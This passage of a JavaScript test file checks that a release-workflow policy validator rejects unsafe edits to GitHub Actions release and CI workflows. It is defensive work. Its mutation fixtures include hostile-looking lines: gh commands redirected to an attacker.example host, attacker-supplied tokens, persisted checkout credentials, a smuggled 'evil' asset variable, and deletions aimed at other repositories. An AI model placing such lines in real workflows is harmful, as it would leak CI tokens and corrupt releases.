      'gh api --method DELETE "repos/$REPOSITORY/releases/tags/$RELEASE_TAG"',
    ),
    source.replace(
      'gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"',
      'gh api --method DELETE "repos/other-owner/other-repo/releases/$RELEASE_ID"',
    ),
    source.replace(
      'gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"',
      'gh api --method DELETE "repos/$REPOSITORY/releases/$OTHER_RELEASE_ID"',
    ),
    injectIntoFirstPublishRun(
      source,
      '          gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"\n',
    ),
  ]) {
    assert.notEqual(mutation, source);
    assert.throws(() => assertReleasePolicy(mutation));
  }
});

test("publish gh commands cannot override the workflow host or token", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const apiRoute = '"repos/$REPOSITORY/releases/$RELEASE_ID/assets"';
  for (const mutation of [
    injectIntoFirstPublishRun(
      source,
      '          GH_HOST=attacker.example gh release view "$RELEASE_TAG" --repo "$REPOSITORY"\n',
    ),
    injectIntoFirstPublishRun(
      source,
      '          GH_ENTERPRISE_TOKEN=attacker gh release view "$RELEASE_TAG" --repo "$REPOSITORY"\n',
    ),
    injectIntoFirstPublishRun(
      source,
      '          GH_TOKEN=attacker gh release view "$RELEASE_TAG" --repo "$REPOSITORY"\n',
    ),
    source.replace(apiRoute, `--hostname attacker.example ${apiRoute}`),
    source.replace(apiRoute, `-H attacker.example ${apiRoute}`),
    replaceInPublish(
      source,
      "GH_TOKEN: ${{ github.token }}",
      "GH_TOKEN: ${{ secrets.RELEASE_TOKEN }}",
    ),
    replaceInPublish(
      source,
      "GH_TOKEN: ${{ github.token }}",
      "GH_TOKEN: ${{ github.token }}\n          GH_HOST: attacker.example",
    ),
  ]) {
    assert.notEqual(mutation, source);
    assert.throws(() => assertReleasePolicy(mutation));
  }
});

test("policy rejects publish when an install gate is removed", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const mutation = source.replace(
    "needs: [verify-and-package, install-smoke, upgrade-smoke]",
    "needs: [verify-and-package]",
  );
  assert.throws(() => assertReleasePolicy(mutation));
});

test("policy rejects an extra uploaded release asset", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const marker = '            set -- "$@" "release-assets/$asset"\n';
  assert.match(source, new RegExp(marker.replaceAll("$", "\\$")));
  const mutation = source.replace(
    marker,
    `${marker}            set -- "$@" "release-assets/extra.tar.gz"\n`,
  );
  assert.throws(() => assertReleasePolicy(mutation));
});

test("policy rejects release assets produced by the Node 26 leg", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const marker =
    "if: matrix.node-version == 24\n        env:\n          RELEASE_TAG:";
  assert.notEqual(source.indexOf(marker), -1, "missing release asset guard");
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        marker,
        "if: matrix.node-version == 26\n        env:\n          RELEASE_TAG:",
      ),
    ),
  );
});

test("policy rejects previous-release selection running as a matrix job", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const selection = jobSource(source, "select-previous-release");
  const matrixSelection = selection.replace(
    "runs-on: ubuntu-latest",
    "strategy:\n      matrix:\n        node-version: [24, 26]\n    runs-on: ubuntu-latest",
  );
  assert.notEqual(matrixSelection, selection, "missing matrix fixture");
  assert.throws(() => assertReleasePolicy(source.replace(selection, matrixSelection)));
});

test("policy rejects release smoke jobs without both supported Node legs", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const jobName of ["install-smoke", "upgrade-smoke"]) {
    const job = jobSource(source, jobName);
    const mutatedJob = job.replace(
      "node-version: [24, 26]",
      "node-version: [24]",
    );
    assert.notEqual(mutatedJob, job, `${jobName} matrix fixture is missing`);
    assert.throws(() => assertReleasePolicy(source.replace(job, mutatedJob)));
  }
});

test("policy rejects a floating macOS runner or incomplete candidate uninstall smoke", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const [required, replacement] of [
    ["macos-14", "macos-latest"],
    ["--uninstall", "--help"],
    ['test ! -e "$page" && test ! -L "$page"', 'test -n "$page"'],
    [
      'test ! -e "$work/home/.codex/skills/openpage"',
      'test -n "$work/home/.codex/skills/openpage"',
    ],
    ["config_before=$(shasum", "config_before=$(printf"],
    ["foreign_before=$(shasum", "foreign_before=$(printf"],
  ]) {
    assert.notEqual(
      source.indexOf(required),
      -1,
      `missing fixture: ${required}`,
    );
    assert.throws(() =>
      assertReleasePolicy(source.replace(required, replacement)),
    );
  }
});

test("policy rejects candidate config and uninstall commands without isolated HOME", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const configWithoutHome = source.replace(
    'HOME="$work/home" XDG_CONFIG_HOME="$work/home/.config" XDG_DATA_HOME="$work/home/.local/share" XDG_CACHE_HOME="$work/home/.cache" XDG_STATE_HOME="$work/home/.local/state" CODEX_HOME="$work/home/.codex" "$page" config get api-url --json',
    'XDG_CONFIG_HOME="$work/home/.config" XDG_DATA_HOME="$work/home/.local/share" XDG_CACHE_HOME="$work/home/.cache" XDG_STATE_HOME="$work/home/.local/state" CODEX_HOME="$work/home/.codex" "$page" config get api-url --json',
  );
  assert.notEqual(configWithoutHome, source, "missing config-get fixture");
  assert.throws(() => assertReleasePolicy(configWithoutHome));

  const uninstallWithoutHome = source.replace(
    /HOME="\$work\/home" (?=XDG_CONFIG_HOME="\$work\/home\/\.config"[^\n]*\n\s+sh "\$PWD\/release-assets\/\$OPENPAGE_INSTALLER_ASSET" --uninstall)/u,
    "",
  );
  assert.notEqual(uninstallWithoutHome, source, "missing uninstall fixture");
  assert.throws(() => assertReleasePolicy(uninstallWithoutHome));
});

test("policy rejects incomplete upgrade installer and page environments", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const upgrade = jobSource(source, "upgrade-smoke");
  for (const variable of [
    "HOME",
    "XDG_CONFIG_HOME",
    "XDG_DATA_HOME",
    "XDG_CACHE_HOME",
    "XDG_STATE_HOME",
    "CODEX_HOME",
  ]) {
    for (const marker of [
      'sh "$PWD/release-assets/$OPENPAGE_INSTALLER_ASSET" --version "$RELEASE_TAG"',
      '"$RUNNER_TEMP/upgrade-prefix/bin/page" --version',
    ]) {
      const mutatedUpgrade = removeEnvironmentBindingBeforeExecution(
        upgrade,
        marker,
        variable,
      );
      assert.throws(() =>
        assertReleasePolicy(source.replace(upgrade, mutatedUpgrade)),
      );
    }
  }
});

test("bootstrap policy rejects incomplete candidate and page environments", async () => {
  const source = await readFile(
    path.join(root, "scripts/release/workflow-bootstrap-upgrade-smoke.sh"),
    "utf8",
  );
  for (const variable of [
    "HOME",
    "XDG_CONFIG_HOME",
    "XDG_DATA_HOME",
    "XDG_CACHE_HOME",
    "XDG_STATE_HOME",
    "CODEX_HOME",
  ]) {
    for (const marker of [
      'sh "$assets/$installer_asset" --version "$tag"',
      '"$prefix/bin/page" --version)',
    ]) {
      assert.throws(() =>
        assertBootstrapUpgradeScript(
          removeEnvironmentBindingBeforeExecution(source, marker, variable),
        ),
      );
    }
  }
});

test("policy rejects persisted checkout credentials", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace("persist-credentials: false", "persist-credentials: true"),
    ),
  );
  const ci = await readFile(
    path.join(root, ".github/workflows/ci.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertCiPolicy(
      ci.replace("persist-credentials: false", "persist-credentials: true"),
    ),
  );
});

test("policy rejects a hardcoded or missing pnpm activation", async () => {
  const release = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertReleasePolicy(
      release.replace(
        "run: sh scripts/activate-pnpm.sh",
        "run: corepack prepare pnpm@11.19.0 --activate",
      ),
    ),
  );

  const ci = await readFile(
    path.join(root, ".github/workflows/ci.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertCiPolicy(
      ci.replace("run: sh scripts/activate-pnpm.sh", "run: pnpm --version"),
    ),
  );
});

test("CI policy rejects packaging a clean checkout before building it", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/ci.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertCiPolicy(source.replace("      - run: pnpm build\n", "")),
  );
  assert.throws(() =>
    assertCiPolicy(
      source
        .replace("      - run: pnpm build\n", "")
        .replace(
          "      - name: Run the relocated packaged CLI\n",
          "      - run: pnpm build\n      - name: Run the relocated packaged CLI\n",
        ),
    ),
  );
});

test("CI policy rejects a duplicated hardcoded release asset count", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/ci.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertCiPolicy(
      source.replace(
        "jq -er '.ok == true'",
        "jq -er '.ok == true and (.distribution.assetNames | length == 5)'",
      ),
    ),
  );
});

test("policy rejects publishing before checksum verification", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        'sha256sum -c "$OPENPAGE_CHECKSUMS_ASSET"',
        "printf 'unchecked\\n'",
      ),
    ),
  );
});

test("policy rejects a bootstrap smoke that does not feed the exact candidate upgrade", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const marker =
    'sh "$PWD/release-assets/$OPENPAGE_INSTALLER_ASSET" --version "$RELEASE_TAG"';
  const offset = source.lastIndexOf(marker);
  assert.notEqual(offset, -1);
  const mutation = `${source.slice(0, offset)}sh install-page.sh --version "$RELEASE_TAG"${source.slice(offset + marker.length)}`;
  assert.throws(() => assertReleasePolicy(mutation));
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        "bash scripts/release/workflow-bootstrap-upgrade-smoke.sh",
        "node scripts/release/materialize-bootstrap.mjs --prefix",
      ),
    ),
  );
  const script = await readFile(
    path.join(root, "scripts/release/workflow-bootstrap-upgrade-smoke.sh"),
    "utf8",
  );
  assert.throws(() =>
    assertBootstrapUpgradeScript(
      script.replace("github-origin-harness.mjs", "unverified-server.mjs"),
    ),
  );
  assert.throws(() =>
    assertBootstrapUpgradeScript(
      script.replace(
        "node scripts/release/validate-workflow-upgrade-inputs.mjs",
        "printf unchecked",
      ),
    ),
  );
});

test("policy rejects duplicated metadata loading and hardcoded release asset names", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const lookup = ". release-metadata/release.env";
  assert.notEqual(source.indexOf(lookup), -1);
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(lookup, `${lookup}\n          ${lookup}`),
    ),
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(lookup, `${lookup}; printf 'OPENPAGE_CLI_ASSET=evil\\n'`),
    ),
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        '"release-assets/$OPENPAGE_INSTALLER_ASSET"',
        '"release-assets/install-page.sh"',
      ),
    ),
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        '"$RUNNER_TEMP/upgrade-home" "$OPENPAGE_INSTALLER_ASSET"',
        '"$RUNNER_TEMP/upgrade-home"',
      ),
    ),
  );
});

test("policy rejects cleanup that is not always-run and ID-scoped", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace("if: ${{ always() &&", "if: ${{ success() &&"),
    ),
  );
  assert.throws(() =>
    assertReleasePolicy(
      source.replace(
        'gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"',
        'gh release delete "$RELEASE_TAG" --yes',
      ),
    ),
  );
});
